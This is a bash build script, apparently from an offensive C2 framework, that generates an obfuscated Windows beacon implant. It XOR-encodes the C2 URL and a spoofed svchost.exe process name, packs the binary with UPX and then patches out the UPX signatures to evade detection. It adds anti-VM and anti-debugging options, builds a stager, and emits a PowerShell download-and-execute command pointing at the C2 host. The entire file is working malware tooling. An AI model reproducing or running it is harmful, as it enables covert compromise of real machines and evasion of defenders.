#!/bin/bash

# === beacon-GEN v1.2 ===

set -euo pipefail

# === CONFIGURATION ===
TARGET=""
URL="https://10.10.14.91:4444"
MALEABLE="/pleasesubscribe/v1/users/"
CLIENT_ID="windows"
C2_HOST="10.10.14.91"
C2_USER=""
C2_PASS=""
C2_PORT=4444
AES_KEY=""
LB2_SERVER_PUBKEY_HEX="${LAZYOWN_BEACON_SERVER_PUBKEY:-}"
USER_AGENT="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
USER_AGENT1="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
USER_AGENT2="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
USER_AGENT3="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
OUTPUT="beacon.exe"
PROCESS_NAME="C:/Windows/System32/svchost.exe"
XOR_KEY_HEX="0x33"
XOR_KEY_DEC="51"
TIMEOUT=15
MAX_SIZE=2097152
BEACON="beacon.enc"
BACKUP="${OUTPUT}.bak"
# === SLEEP OBFUSCATION + SOCKS + PROFILE (new) ===
SLEEP_BASE=6000
MIN_JITTER=30
MAX_JITTER=60
SLEEP_OBFUSCATION=""
SLEEP_ENCRYPT_HEAP="1"
SLEEP_INDIRECT_SYSCALLS="1"
SOCKS_ENABLED="0"
SOCKS_BIND_ADDR="127.0.0.1"
SOCKS_BIND_PORT="1080"
TLS_JA3_HASH=""
DNS_DOMAIN=""
# === LEER ARGUMENTOS ===
# Uso: script.sh [TARGET] [URL] [MALEABLE] [CLIENT_ID] ... [OUTPUT]
# Puedes pasar hasta 14 argumentos (todos los que tienes)

# === FUNCIONES ===
show_help() {
    echo "Uso: $0 [opciones]"
    echo ""
    echo "Opciones:"
    echo "  --target IP               Target IP address (optional)"
    echo "  --url URL                 URL base del C2 (por defecto: $URL)"
    echo "  --maleable PATH           Ruta maleable (por defecto: $MALEABLE)"
    echo "  --client-id ID            ID del cliente (por defecto: $CLIENT_ID)"
    echo "  --c2-host IP              Host del C2 (por defecto: $C2_HOST)"
    echo "  --c2-user USER            Usuario del C2 (por defecto: $C2_USER)"
    echo "  --c2-pass PASS            C2 password (default: $C2_PASS)"
    echo "  --c2-port PORT            Puerto del C2 (por defecto: $C2_PORT)"
    echo "  --aes-key HEX             Clave AES (por defecto: $AES_KEY)"
    echo "  --server-pubkey HEX       Clave pública X25519 pineada del servidor LB2 (64 hex)"
    echo "  --user-agent UA           User-Agent principal"
    echo "  --user-agent1 UA          User-Agent 1"
    echo "  --user-agent2 UA          User-Agent 2"
    echo "  --user-agent3 UA          User-Agent 3"
    echo "  --key                     0x33 Clave XOR en hexadecimal (por defecto: $XOR_KEY_HEX)"
    echo "  --output FILE             Nombre del archivo de salida (por defecto: $OUTPUT)"
    echo "  -h, --help                Muestra esta ayuda"
    echo "  Ejemplo:                  ./gen_beacon.sh --target 192.168.1.50 --url https://c2.ejemplo.com:8443 --maleable /api/v2/submit --client-id win10-pro --c2-host 192.168.1.10 --c2-user AdminC2 --c2-pass "CHANGE_ME_C2_PASS" --c2-port 8443 --aes-key aabbccddeeff00112233445566778899aabbccddeeff00112233445566778899 --user-agent \"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\" --user-agent1 \"Chrome/120.0.0.0 Safari/537.36\" --user-agent2 \"CustomAgent/1.0 (compatible)\" --user-agent3 "BotNet-X/2.5" --key 0x33 --output beacon_personalizado.exe"
    exit 0
}

# === PROCESAR ARGUMENTOS ===
while [[ $# -gt 0 ]]; do
    case $1 in
        --target)
            TARGET="$2"
            shift 2
            ;;
        --url)
            URL="$2"
            shift 2
            ;;
        --maleable)
            MALEABLE="$2"
            shift 2
            ;;
        --client-id)
            CLIENT_ID="$2"
            shift 2
            ;;
        --c2-host)
            C2_HOST="$2"
            shift 2
            ;;
        --c2-user)
            C2_USER="$2"
            shift 2
            ;;
        --c2-pass)
            C2_PASS="$2"
            shift 2
            ;;
        --c2-port)
            C2_PORT="$2"
            shift 2
            ;;
        --aes-key)
            AES_KEY="$2"
            shift 2
            ;;
        --server-pubkey)
            LB2_SERVER_PUBKEY_HEX="$2"
            shift 2
            ;;
        --user-agent)
            USER_AGENT="$2"
            shift 2
            ;;
        --user-agent1)
            USER_AGENT1="$2"
            shift 2
            ;;
        --user-agent2)
            USER_AGENT2="$2"
            shift 2
            ;;
        --user-agent3)
            USER_AGENT3="$2"
            shift 2
            ;;
        --key)
            XOR_KEY_HEX="$2"
            XOR_KEY_DEC=$(printf "%d" $XOR_KEY_HEX 2>/dev/null || echo "51")
            if ! [[ "$XOR_KEY_DEC" =~ ^[0-9]+$ ]]; then
                echo "[-] Invalid XOR key after conversion"
                exit 1
            fi
            shift 2
            ;;            
        --output)
            OUTPUT="$2"
            shift 2
            ;;
        --sleep-base)
            SLEEP_BASE="$2"
            shift 2
            ;;
        --min-jitter)
            MIN_JITTER="$2"
            shift 2
            ;;
        --max-jitter)
            MAX_JITTER="$2"
            shift 2
            ;;
        --sleep-obfuscation)
            SLEEP_OBFUSCATION="$2"
            shift 2
            ;;
        --sleep-encrypt-heap)
            SLEEP_ENCRYPT_HEAP="$2"
            shift 2
            ;;
        --sleep-indirect)
            SLEEP_INDIRECT_SYSCALLS="$2"
            shift 2
            ;;
        --socks-enabled)
            SOCKS_ENABLED="$2"
            shift 2
            ;;
        --socks-addr)
            SOCKS_BIND_ADDR="$2"
            shift 2
            ;;
        --socks-port)
            SOCKS_BIND_PORT="$2"
            shift 2
            ;;
        --tls-ja3)
            TLS_JA3_HASH="$2"
            shift 2
            ;;
        --dns-domain)
            DNS_DOMAIN="$2"
            shift 2
            ;;
        -h|--help)
            show_help
            ;;
        *)
            echo "Error: unknown option: $1"
            echo "Usa --help para ver las opciones."
            exit 1
            ;;
    esac
done

# === ANTI-ANALYSIS DEFAULTS FROM PAYLOAD (configurable) ===
# Reads payload.json anti_analysis and exports AA_* build-time defaults;
# explicit environment variables from the caller win over the payload.
if [ -f "${PAYLOAD_FILE:-../../../payload.json}" ]; then
    eval "$(python3 - "${PAYLOAD_FILE:-../../../payload.json}" <<'PYAA'
import json, os, shlex, sys
try:
    aa = json.load(open(sys.argv[1])).get("anti_analysis", {})
except Exception:
    aa = {}

def setting(name, default):
    raw = os.environ.get(name)
    if raw is not None:
        return str(raw)
    return str(default)

print("export AA_SKIP_DEBUGGER=" + shlex.quote(setting("AA_SKIP_DEBUGGER", int(bool(aa.get("skip_debugger", 0))))))
print("export AA_SKIP_BIOS=" + shlex.quote(setting("AA_SKIP_BIOS", int(bool(aa.get("skip_bios", 0))))))
print("export AA_SKIP_UPTIME=" + shlex.quote(setting("AA_SKIP_UPTIME", int(bool(aa.get("skip_uptime", 0))))))
print("export AA_SKIP_RAM=" + shlex.quote(setting("AA_SKIP_RAM", int(bool(aa.get("skip_ram", 0))))))
print("export AA_JITTER_SLEEP=" + shlex.quote(setting("AA_JITTER_SLEEP", int(aa.get("pre_stage_jitter_sec", 0)))))
raw_tokens = str(aa.get("bios_blacklist", "VMWARE,VBOX,XEN,QEMU,INNOTEK"))
tokens = [t.strip() for t in raw_tokens.split(",") if t.strip()]
print("export AA_BIOS_TOKENS_C=" + shlex.quote(",".join('"%s"' % t for t in tokens)))
def truthy(value):
    return str(value).strip().lower() in ("1", "true", "yes", "on")
flags = ""
if truthy(aa.get("allow_vm_build", 0)):
    flags += " -DLZ_ALLOW_VM"
if truthy(aa.get("lab_insecure_tls", 0)):
    flags += " -DLZ_LAB_INSECURE_TLS"
print("export AA_LAB_CFLAGS=" + shlex.quote(flags))
PYAA
)" || true
fi

if [[ -z "$C2_USER" || -z "$C2_PASS" ]]; then
    echo "[-] C2 credentials are required: pass --c2-user and --c2-pass" >&2
    exit 1
fi

# === XOR STRING TO BYTES ===
xor_string() {
    local str="$1"
    local key=$2
    local bytes=()
    for (( i=0; i<${#str}; i++ )); do
        local char="${str:$i:1}"
        local val=$(printf '%d' "'$char")
        bytes+=($(( val ^ key )))
    done
    local IFS=", "
    echo "${bytes[*]}"
}

# Generar arrays ofuscados
OBF_URL_BYTES=$(xor_string "$URL" $XOR_KEY_DEC)
OBF_PROC_BYTES=$(xor_string "$PROCESS_NAME" $XOR_KEY_DEC)
OBF_UA_BYTES=$(xor_string "$USER_AGENT" $XOR_KEY_DEC)

# === SHOW FINAL CONFIGURATION ===
echo "=== CURRENT CONFIGURATION ==="
echo "TARGET: $TARGET"
echo "URL: $URL"
echo "MALEABLE: $MALEABLE"
echo "CLIENT_ID: $CLIENT_ID"
echo "C2_HOST: $C2_HOST"
echo "C2_USER: $C2_USER"
echo "C2_PASS: [redacted]"
echo "C2_PORT: $C2_PORT"
echo "AES_KEY: $AES_KEY"
echo "USER_AGENT: $USER_AGENT"
echo "USER_AGENT1: $USER_AGENT1"
echo "USER_AGENT2: $USER_AGENT2"
echo "USER_AGENT3: $USER_AGENT3"
echo "KEY: $XOR_KEY_HEX"
echo "OUTPUT: $OUTPUT"
echo "SLEEP_BASE: ${SLEEP_BASE}ms"
echo "MIN_JITTER: ${MIN_JITTER}%"
echo "MAX_JITTER: ${MAX_JITTER}%"
echo "SLEEP_OBFUSCATION: ${SLEEP_OBFUSCATION}"
echo "SOCKS: enabled=${SOCKS_ENABLED} addr=${SOCKS_BIND_ADDR} port=${SOCKS_BIND_PORT}"
echo "TLS_JA3: ${TLS_JA3_HASH}"
echo "DNS_DOMAIN: ${DNS_DOMAIN}"

chmod +x build.sh && ./build.sh

# === GENERAR Makefile ===
cat > Makefile << EOF
.PHONY: windows clean upx
windows: beacon.c
	x86_64-w64-mingw32-gcc beacon.c aes.c cJSON.c lb2/lb2.c lb2/curve25519-donna.c lb2/randombytes_impl.c lb2/common/fips202.c lb2/common/sha2.c lb2/mlkem/cbd.c lb2/mlkem/indcpa.c lb2/mlkem/kem.c lb2/mlkem/ntt.c lb2/mlkem/poly.c lb2/mlkem/polyvec.c lb2/mlkem/reduce.c lb2/mlkem/symmetric-shake.c lb2/mlkem/verify.c COFFLoader.o -o $OUTPUT -lwinhttp -lcrypt32 -lws2_32 -liphlpapi -lbcrypt -lshlwapi -lrpcrt4 -lole32 -loleaut32 -luser32 -lntdll -lpsapi -lnetapi32 -lmpr -lsecur32 -DUNICODE -D_UNICODE -D_CRT_SECURE_NO_WARNINGS -I lb2 -I lb2/mlkem -I lb2/common -I . ${AA_LAB_CFLAGS:-}
clean:
	#rm -f $OUTPUT beacon.c
upx:
	upx --best --ultra-brute $OUTPUT
EOF

if [[ -n "$LB2_SERVER_PUBKEY_HEX" && ! "$LB2_SERVER_PUBKEY_HEX" =~ ^[0-9a-fA-F]{64}$ ]]; then
    echo "[!] --server-pubkey must be exactly 64 hex characters (X25519 public key)" >&2
    exit 1
fi
if [[ -z "$LB2_SERVER_PUBKEY_HEX" ]]; then
    echo "[!] WARNING: no pinned LB2 server public key configured; beacon will fail closed until --server-pubkey is provided" >&2
fi

env C2_HOST="$C2_HOST" C2_PASS="$C2_PASS" C2_PORT="$C2_PORT" C2_USER="$C2_USER" CLIENT_ID="$CLIENT_ID" LB2_SERVER_PUBKEY_HEX="$LB2_SERVER_PUBKEY_HEX" MALEABLE="$MALEABLE" MAX_JITTER="$MAX_JITTER" MAX_SIZE="$MAX_SIZE" MIN_JITTER="$MIN_JITTER" OBF_PROC_BYTES="$OBF_PROC_BYTES" OBF_UA_BYTES="$OBF_UA_BYTES" SLEEP_BASE="$SLEEP_BASE" TIMEOUT="$TIMEOUT" URL="$URL" USER_AGENT="$USER_AGENT" USER_AGENT1="$USER_AGENT1" USER_AGENT2="$USER_AGENT2" USER_AGENT3="$USER_AGENT3" XOR_KEY_HEX="$XOR_KEY_HEX" python3 render_template.py templates/beacon.c.in beacon.c

echo "[+] Generated beacon.c"
make windows
make clean
make upx
echo "[+] Compiled: $OUTPUT"

# Verificar que el archivo existe
if [[ ! -f "$OUTPUT" ]]; then
    echo "Error: $OUTPUT no encontrado" >&2
    exit 1
fi

crc32() {
    python3 -c "
import sys
import zlib
try:
    with open('$1', 'rb') as f:
        data = f.read()
        crc = zlib.crc32(data) & 0xFFFFFFFF
        print('%08X' % crc)
except Exception as e:
    print('ERROR: %s' % e, file=sys.stderr)
    sys.exit(1)
"
}

echo "[+] CRC32 inicial:"
crc32 "$OUTPUT" || { echo "[-] Error calculating CRC32. Does the file exist?"; exit 1; }

# 1. Parchear firma UPX! en el cuerpo
echo "[+] Parcheando 'UPX!'..."
perl -i -0777 -pe 's/UPX!.{4}/\0\0\0\0\0\0\0\0/gs' "$OUTPUT"

# 2. Parchear nombres de secciones UPX0, UPX1, UPX2 en cabecera PE (binario exacto)
echo "[+] Parcheando nombres de secciones en cabecera PE..."
perl -i -0777 -pe 's/\x2E\x55\x50\x58\x30\x00\x00\x00/\x2E\x74\x65\x78\x74\x00\x00\x00/gs' "$OUTPUT"  # .UPX0 → .text
perl -i -0777 -pe 's/\x2E\x55\x50\x58\x31\x00\x00\x00/\x2E\x64\x61\x74\x61\x00\x00\x00/gs' "$OUTPUT"  # .UPX1 → .data
perl -i -0777 -pe 's/\x2E\x55\x50\x58\x32\x00\x00\x00/\x2E\x62\x73\x73\x00\x00\x00\x00/gs' "$OUTPUT"  # .UPX2 → .bss

# 3. Parchear cualquier cadena "UPX0", "UPX1", "UPX2" en TODO el binario (no solo headers)
echo "[+] Eliminando cadenas residuales UPX0/UPX1/UPX2 en cuerpo del binario..."
perl -i -0777 -pe 's/UPX0/SEC0/gs; s/UPX1/SEC1/gs; s/UPX2/SEC2/gs' "$OUTPUT"

# 4. Opcional: Parchear cadena de info UPX
echo "[+] Parcheando cadena informativa de UPX (si existe)..."
perl -i -0777 -pe 's/\$Info: This file is packed with the UPX executable packer.*/\$Info: This file is totally legit, bro./gs' "$OUTPUT"

echo "[+] CRC32 tras parches:"
crc32 "$OUTPUT" || { echo "[-] Error calculating CRC32 after patching."; exit 1; }

echo "[+] Verificando cadenas UPX:"
if strings "$OUTPUT" | grep -i UPX; then
    echo "[-] Oops! Traces remain. Consider more obfuscation."
else
    echo "[+] Clean! No UPX strings found."
fi

echo "[+] Payload ready for delivery!"

# Encrypt/backup the FINAL patched binary so beacon.enc, stub SHA256 and
# $OUTPUT all commit to the same bytes.
perl -e '
    $key = 0x33;
    open my $fh, "<", $ARGV[0] or die $!;
    binmode $fh;
    while (read($fh, $byte, 1)) {
        print chr(ord($byte) ^ $key);
    }
' "$OUTPUT" | base64 > "$BEACON"

echo "[+] Backup: $OUTPUT -> $BACKUP"
cp "$OUTPUT" "$BACKUP"

STAGE_SHA_HEX="$(sha256sum "$OUTPUT" | cut -d' ' -f1)"
echo "[+] Stage integrity pinned: $STAGE_SHA_HEX"

env C2_HOST="$C2_HOST" STAGE_SHA_HEX="$STAGE_SHA_HEX" STAGE_PORT="${STAGE_PORT:-80}" AA_SKIP_DEBUGGER="${AA_SKIP_DEBUGGER:-0}" AA_SKIP_BIOS="${AA_SKIP_BIOS:-0}" AA_SKIP_UPTIME="${AA_SKIP_UPTIME:-0}" AA_SKIP_RAM="${AA_SKIP_RAM:-0}" AA_JITTER_SLEEP="${AA_JITTER_SLEEP:-0}" AA_BIOS_TOKENS_C="${AA_BIOS_TOKENS_C:-\"VMWARE\", \"VBOX\", \"XEN\", \"QEMU\", \"INNOTEK\"}" python3 render_template.py templates/stub.c.in stub.c
x86_64-w64-mingw32-gcc -o stub.exe stub.c -lwinhttp -ladvapi32 -lbcrypt -s -Os -static -fno-stack-protector -lcrypt32 -lmsvcrt ${AA_LAB_CFLAGS:-} && upx --best --ultra-brute  stub.exe
echo "powershell -c \"Invoke-WebRequest 'http://$C2_HOST/stub.exe' -OutFile 'stub.exe'; Start-Process 'stub.exe'\""
# === GENERATE RANDOM ID (12 alphanumeric characters) ===
ID=$(head /dev/urandom | tr -dc 'a-zA-Z0-9' | fold -w 12 | head -n 1)

# === FECHA ACTUAL ===
CREATED=$(date '+%Y-%m-%d %H:%M:%S')

# === BINARY PATH (adjust to your structure) ===
BINARY_PATH="$(pwd)/${OUTPUT}"
WORKING_PATH="$(pwd)"

# === PAYLOAD (usando C2_HOST y OUTPUT) ===
PAYLOAD="powershell -c 'Invoke-WebRequest 'http://${C2_HOST}/${OUTPUT}' -OutFile '${OUTPUT}'; Start-Process '${OUTPUT}''"

# === GENERAR EL ARCHIVO JSON ===
cat > implant_config_$CLIENT_ID.json << EOF
{
    "id": "$ID",
    "name": "$CLIENT_ID",
    "runtime_client_id": true,
    "binary": "$BINARY_PATH",
    "url_binary": "http://${C2_HOST}/${OUTPUT}",
    "os_id": "1",
    "os": "windows",
    "rhost": "",
    "log": "${CLIENT_ID}.log",
    "user_agent": "$USER_AGENT",
    "maleable_route": "$MALEABLE",
    "url": "$URL",
    "sleep": "6",
    "username": "$C2_USER",
    "password": "$C2_PASS",
    "working_path": "$WORKING_PATH",
    "payload": "$PAYLOAD",
    "created": "$CREATED"
}
EOF

echo "File 'implant_config_windows.json' generated successfully."
